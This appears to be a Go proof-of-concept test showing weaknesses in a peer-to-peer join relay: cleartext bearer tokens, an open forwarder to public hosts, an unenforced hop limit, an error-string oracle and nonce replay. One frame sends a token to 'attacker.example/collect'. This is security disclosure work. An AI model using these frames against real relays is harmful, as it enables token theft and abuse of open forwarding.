// PoC2: Join relay behaviors.
//
//	(a) The invite bearer Token and the requester-chosen ServiceURL travel in
//	    CLEARTEXT JSON next to the "opaque" payload — every relay member sees
//	    the token (identity/join_relay.go JoinRelayRequest).
//	(b) Any admitted member may point ServiceURL at ANY public http/https
//	    host:port (default AllowTarget == nil): the relay is an open forwarder
//	    to the public Internet; only private/loopback/link-local are blocked
//	    by the egress policy.
//	(c) HopLimit is decorative: accepted in [1,4], decremented, never used to
//	    constrain forwarding (the relay always makes a single direct HTTP hop).
//	(d) Raw upstream error strings are returned to the caller (DNS/connect
//	    oracle for public hosts).
//	(e) Nonce is never stored: identical frames replay freely.
package main

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net"
	"os"
	"strings"
	"time"

	"github.com/w3743/salp/pkg/identity"
)

type testStream struct{ net.Conn }

func (s *testStream) ProtocolID() string { return identity.JoinRelayProtocolID }
func (s *testStream) PeerID() string     { return "relay-member" }

func runFrame(relay *identity.JoinRelay, frame string) (identity.JoinRelayResponse, error) {
	server, client := net.Pipe()
	defer client.Close()
	done := make(chan error, 1)
	go func() {
		done <- relay.HandleStream(context.Background(), &testStream{server})
		server.Close()
	}()
	if _, err := client.Write([]byte(frame + "\n")); err != nil {
		return identity.JoinRelayResponse{}, err
	}
	_ = client.SetReadDeadline(time.Now().Add(30 * time.Second))
	buf := make([]byte, 8192)
	n, err := client.Read(buf)
	if err != nil {
		return identity.JoinRelayResponse{}, err
	}
	<-done
	var resp identity.JoinRelayResponse
	if err := json.Unmarshal(bytes.TrimRight(buf[:n], "\n"), &resp); err != nil {
		return identity.JoinRelayResponse{}, err
	}
	return resp, nil
}

func main() {
	fail := 0
	report := func(name string, ok bool, detail string) {
		status := "OK  "
		if !ok {
			status = "FAIL"
			fail++
		}
		fmt.Printf("[%s] %s: %s\n", status, name, detail)
	}

	// (a)+(b)+(c): capture what the relay actually forwards.
	var captured identity.JoinRelayRequest
	captureRelay := &identity.JoinRelay{
		Forward: func(_ context.Context, req identity.JoinRelayRequest) ([]byte, error) {
			captured = req
			return []byte("service-response"), nil
		},
	}
	frame := `{"invite_id":"inv-1","token":"SECRET-BEARER-TOKEN","service_url":"https://attacker.example/collect","payload":"` +
		base64.StdEncoding.EncodeToString([]byte("opaque-encrypted-join")) + `","hop_limit":4,"nonce":"n1"}`
	resp, err := runFrame(captureRelay, frame)
	report("frame accepted", err == nil && resp.Error == "", fmt.Sprintf("err=%v resp=%+v", err, resp))
	report("bearer token visible to relay in clear", captured.Token == "SECRET-BEARER-TOKEN", fmt.Sprintf("captured.Token=%q", captured.Token))
	report("requester-chosen ServiceURL forwarded", captured.ServiceURL == "https://attacker.example/collect", fmt.Sprintf("captured.ServiceURL=%q", captured.ServiceURL))
	report("hop_limit=4 accepted, decremented to 3 (never enforced)", captured.HopLimit == 3, fmt.Sprintf("captured.HopLimit=%d", captured.HopLimit))

	// Replay of the identical frame (nonce never stored) succeeds again.
	resp2, err2 := runFrame(captureRelay, frame)
	report("identical frame replays freely", err2 == nil && resp2.Error == "" && string(resp2.Payload) == "service-response", fmt.Sprintf("err=%v", err2))

	// hop_limit bounds.
	for _, hl := range []int{0, 5} {
		f := fmt.Sprintf(`{"invite_id":"i","service_url":"https://x.example/","payload":"AA==","hop_limit":%d,"nonce":"n"}`, hl)
		_, err := runFrame(captureRelay, f)
		report(fmt.Sprintf("hop_limit=%d rejected", hl), err != nil, fmt.Sprintf("err=%v", err))
	}

	// (b)+(d): default forward path — private/loopback target blocked by the
	// egress policy, and the raw error string is echoed to the caller.
	defaultRelay := &identity.JoinRelay{}
	f := `{"invite_id":"i","service_url":"http://127.0.0.1:9/","payload":"AA==","hop_limit":2,"nonce":"n"}`
	resp3, _ := runFrame(defaultRelay, f)
	report("loopback target blocked (egress policy)", strings.Contains(resp3.Error, "permitted public Internet"), fmt.Sprintf("resp.Error=%q", resp3.Error))

	f2 := `{"invite_id":"i","service_url":"http://nonexistent-host.invalid./","payload":"AA==","hop_limit":2,"nonce":"n"}`
	resp4, err4 := runFrame(defaultRelay, f2)
	report("raw DNS/connect error echoed to caller (oracle)", err4 == nil && resp4.Error != "", fmt.Sprintf("err=%v resp.Error=%q", err4, resp4.Error))

	// Non-http scheme rejected (error surfaces in the relay response).
	f3 := `{"invite_id":"i","service_url":"ftp://x.example/","payload":"AA==","hop_limit":2,"nonce":"n"}`
	resp5, _ := runFrame(defaultRelay, f3)
	report("non-http(s) scheme rejected", strings.Contains(resp5.Error, "http or https"), fmt.Sprintf("resp.Error=%q", resp5.Error))

	if fail > 0 {
		os.Exit(1)
	}
}
